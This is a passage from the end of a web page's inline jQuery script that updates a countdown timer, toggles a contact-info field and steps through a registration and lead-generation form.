                    const minutes = Math.floor((timeRemaining % (1000 * 60 * 60)) / (1000 * 60));
                    const seconds = Math.floor((timeRemaining % (1000 * 60)) / 1000);

                    $('#days').text(days);
                    $('#hours').text(hours);
                    $('#minutes').text(minutes);
                    $('#seconds').text(seconds);
                } else {
                    $('#jobcountdown').text("Countdown ended");
                }
            }

            // Update the countdown every second
            setInterval(updateCountdown, 1000);


            jQuery('.hide_show_text_field').change(function() {
                if($(this).val() == "Other") {
                    
                    $(this).parent().parent().children(".contact-info").show();
                } else {
                    $(this).parent().parent().children(".contact-info").hide();
                }
                
            });

            jQuery(".creative_register_btn").on('click',function() {
                console.log("hi");
                
                jQuery(".register_cta_content").hide();
                jQuery(".ad_banner_form_wrapeer").show();
            });

            jQuery(".form_step_btn").on("click",function() {
                jQuery(".field_step_1").hide();
                jQuery(".field_step_2").show();
                jQuery("button.submit_classroom_lead_generation_form.form_step_1").show();
            })
        });
    </script>
</body>
</html>